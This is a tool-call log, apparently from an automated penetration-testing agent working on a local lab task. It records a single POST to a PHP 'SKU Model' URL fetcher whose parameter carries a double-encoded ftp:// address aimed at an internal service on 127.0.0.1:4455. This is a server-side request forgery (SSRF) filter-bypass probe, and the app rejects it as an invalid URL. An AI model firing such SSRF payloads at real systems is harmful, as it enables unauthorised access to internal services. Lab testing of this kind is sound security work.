# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: probe_sku_url_proxy_bypass_ftp
- **Call ID**: 3EecUuJ5UfolRAFVkObls9DEi5f

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=ftp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (306 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

url=ftp%253A%252F%252F127.0.0.1%253A4455%252Fsku_process
[info] remote 127.0.0.1:8081 is open
[info] dns: 173ns, connect: 287.832µs, server: 19.92039ms, total: 21.290637ms
[info] response: HTTP/1.1 200 OK (body size: 587)
[info] request packet [size:306] saved to /home/djx/yakit-projects/temp/http-request-246982838.txt
[info] response packet [size:785] saved to /home/djx/yakit-projects/temp/http-response-2583399985.txt
[info] response packet (785 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 03:08:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 587

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="ftp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
